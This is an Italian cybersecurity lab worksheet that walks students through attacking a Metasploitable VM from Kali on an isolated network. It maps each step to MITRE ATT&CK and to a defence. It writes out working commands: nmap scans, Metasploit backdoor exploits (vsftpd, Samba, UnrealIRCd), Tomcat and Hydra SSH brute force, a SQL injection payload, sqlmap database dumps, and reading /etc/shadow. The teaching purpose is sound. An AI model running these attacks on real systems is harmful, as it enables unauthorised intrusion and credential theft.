# Laboratorio Kali vs Metasploitable — esercizi per fase

Segui gli esercizi nell'ordine della **Kill Chain**, lo stesso del gioco BREACH. Prima però leggi le **regole di sicurezza** nel [README](README.md): si attacca **solo Metasploitable**, in **rete isolata**.

In tutti i comandi `$BERSAGLIO` è l'IP di Metasploitable (vedi README passo 5). Impostalo una volta nel terminale di Kali:
```bash
export BERSAGLIO=192.168.56.101   # metti l'IP vero di Metasploitable
```

Per ogni esercizio: **comando → cosa aspettarti → la carta del gioco → la difesa che lo ferma**. Compila la [scheda_studente.md](scheda_studente.md) mentre lavori.

---

## Fase 1 — Ricognizione

### 1.1 Scansione delle porte (carta: **Nmap**)
```bash
nmap -sV $BERSAGLIO
```
Cosa aspettarti: un lungo elenco di porte aperte con la versione del servizio — FTP (21), SSH (22), Telnet (23), HTTP (80), Samba (139/445), MySQL (3306), Tomcat (8180) e altre. Metasploitable è "piena di porte" apposta.

Scansione completa e più dettagliata (più lenta):
```bash
nmap -sS -sV -O -p- $BERSAGLIO
```

**MITRE ATT&CK:** T1595 Active Scanning · T1046 Network Service Discovery.
**Difesa (Blue):** un IDS/firewall nota la scansione. Nel gioco è la difesa **Rete** (Firewall/IDS) che ti rileva.

### 1.2 Esplorare il sito web (carte: **Dirb**, **Nikto**)
Apri nel browser di Kali `http://$BERSAGLIO/` : trovi diverse app vulnerabili, tra cui **DVWA** e **Mutillidae**.
```bash
dirb http://$BERSAGLIO/            # cartelle nascoste
nikto -h http://$BERSAGLIO/        # configurazioni web insicure
```
**Difesa:** un WAF e l'analisi dei log web riconoscono questi scanner (carte **WAF**, **Analisi dei log web**).

---

## Fase 2 — Preparazione (Weaponization)
Qui nel mondo reale si prepara l'arma sul proprio computer. In laboratorio avvii **Metasploit**, la "cassetta degli attrezzi" che useremo nelle fasi successive:
```bash
msfconsole
```
Lascialo aperto: i comandi `use ...` delle prossime fasi si danno qui dentro.

---

## Fase 3 / 4 — Consegna e Accesso (il primo accesso)

Qui si ottiene la prima shell. Tre strade classiche su Metasploitable.

### 3.1 Backdoor di vsftpd 2.3.4 (carta: **Exploit pubblico**)
Il server FTP di Metasploitable ha una versione con una backdoor nota. Dentro `msfconsole`:
```
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.101
run
```
Cosa aspettarti: si apre una **shell di root**. Prova:
```
whoami      → root
```
**MITRE ATT&CK:** T1190 Exploit Public-Facing Application.
**Difesa:** tenere aggiornati i software (carta **Patch management** · mitigazione M1051). Una versione aggiornata di vsftpd non ha la backdoor.

### 3.2 Samba usermap_script
```
use exploit/multi/samba/usermap_script
set RHOSTS 192.168.56.101
run
```
Anche qui si ottiene una shell di root. **ATT&CK:** T1190. **Difesa:** patch + segmentazione di rete (carte **Patch management**, **Firewall e segmentazione**).

### 3.3 Backdoor di UnrealIRCd
```
use exploit/unix/irc/unreal_ircd_3281_backdoor
set RHOSTS 192.168.56.101
run
```
**Difesa:** rimuovere servizi inutili e aggiornarli (carta **Hardening** · M1042 Disable or Remove Feature or Program).

---

## Fase 4 bis — Credenziali deboli e di default

### 4.1 Tomcat con credenziali di default (carta: **Credenziali di default**)
Metasploitable espone Tomcat sulla porta 8180 con utenti deboli. Forzatura con Metasploit:
```
use auxiliary/scanner/http/tomcat_mgr_login
set RHOSTS 192.168.56.101
set RPORT 8180
run
```
Cosa aspettarti: trova coppie come `tomcat/tomcat` o `admin/`...
**MITRE ATT&CK:** T1078.001 Default Accounts.
**Difesa:** cambiare le password di fabbrica (carta **Hardening** · M1027 Password Policies) e MFA (carta **MFA** · M1032).

### 4.2 Forzare un login con Hydra (carta: **Credential stuffing / RDP**)
Esempio su SSH con una piccola lista di password:
```bash
hydra -l msfadmin -P /usr/share/wordlists/metasploit/unix_passwords.txt ssh://$BERSAGLIO
```
Cosa aspettarti: trova `msfadmin` / `msfadmin`.
**MITRE ATT&CK:** T1110 Brute Force.
**Difesa:** password forti, blocco dopo N tentativi, MFA (carte **MFA**, **Minimo privilegio**).

---

## Fase 5 — Web: SQL injection vera (carte: **SQL injection**, **Download del dump**)

Questa è la più "da corso". Usa **DVWA** su Metasploitable.

1. Nel browser di Kali apri `http://$BERSAGLIO/dvwa/`, login `admin` / `password`.
2. In **DVWA Security** metti il livello su **low**.
3. Vai su **SQL Injection**. Il parametro `id` nell'URL è vulnerabile.

Prova a mano, nel campo `id`:
```
1' OR '1'='1
```
Poi in automatico con **sqlmap** (prendi il cookie di sessione dalla pagina, nel menu Rete/Strumenti sviluppatore del browser):
```bash
sqlmap -u "http://$BERSAGLIO/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="security=low; PHPSESSID=METTI_IL_TUO" --batch --dbs
```
Per estrarre gli utenti e le password (hash):
```bash
sqlmap -u "http://$BERSAGLIO/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="security=low; PHPSESSID=METTI_IL_TUO" --batch -D dvwa -T users --dump
```
Cosa aspettarti: l'elenco degli utenti con gli hash delle password, che poi si possono provare a decifrare (es. con `john`).

**MITRE ATT&CK:** T1190 Exploit Public-Facing Application · T1213 Data from Information Repositories.
**Difesa (Blue):** scrivere il codice in modo sicuro / query parametrizzate (carta **Patch management**), un **WAF** (M1050) e il **DLP** sui dati (carta **DLP sull'EHR** · M1057). Rimetti DVWA su security **high** e riprova la stessa injection: non funziona più. È la dimostrazione pratica della difesa.

---

## Fase 5/6 — Dopo la shell: esplorare e restare

Una volta che hai una shell (es. da vsftpd), sei root su Metasploitable. Guarda cosa vedrebbe un attaccante:
```
id
uname -a
cat /etc/passwd        # elenco utenti
cat /etc/shadow        # hash delle password (solo da root)
netstat -tulpn         # servizi attivi
```
**MITRE ATT&CK:** T1003 OS Credential Dumping · T1083 File and Directory Discovery.
**Difesa:** minimo privilegio e EDR (carte **Minimo privilegio / PAM** · M1026, **EDR** · M1040).

---

## Fase 7 — Impatto

Qui nel laboratorio **ci si ferma**: non si cancellano né si cifrano file, anche su Metasploitable, per non doverla reinstallare e per prendere l'abitudine giusta. L'impatto (ransomware, furto dati, DDoS) si **studia** nel gioco, non si esegue nel lab.

A dimostrazione di aver raggiunto l'obiettivo basta un file di prova:
```
echo "accesso dimostrato il $(date) - esercitazione corso" > /root/PROVA_LAB.txt
```

**MITRE ATT&CK:** fase Impact (T1486 Ransomware, T1565 Data Manipulation, T1499 DoS) — solo teoria.
**Difesa:** backup offline (M1053), crittografia (M1041), piano di risposta.

---

## Riepilogo: lab ↔ gioco ↔ ATT&CK

| Fase | Esercizio reale | Carta BREACH | ATT&CK | Difesa |
|---|---|---|---|---|
| 1 | `nmap -sV` | Nmap | T1595 / T1046 | Firewall, IDS |
| 1 | `dirb`, `nikto` | Dirb, Nikto | T1595.002 | WAF, log web |
| 3-4 | vsftpd backdoor | Exploit pubblico | T1190 | Patch (M1051) |
| 3-4 | Samba usermap | Exploit pubblico | T1190 | Patch, segmentazione |
| 4 | Tomcat default | Credenziali di default | T1078.001 | Hardening (M1027), MFA (M1032) |
| 4 | `hydra` SSH | Credential stuffing | T1110 | MFA, blocco tentativi |
| 5 | `sqlmap` su DVWA | SQL injection | T1190 / T1213 | Codice sicuro, WAF (M1050), DLP (M1057) |
| 5-6 | shell + `/etc/shadow` | Movimento laterale | T1003 / T1083 | Minimo privilegio (M1026), EDR (M1040) |
| 7 | (solo studio) | Ransomware, furto | T1486 / T1565 | Backup (M1053), crittografia (M1041) |

Quando hai finito, **spegni le macchine**. Hai appena fatto, in un ambiente sicuro, le stesse cose che nel gioco fai cliccando una carta — e hai visto che ogni attacco ha una difesa che lo ferma.
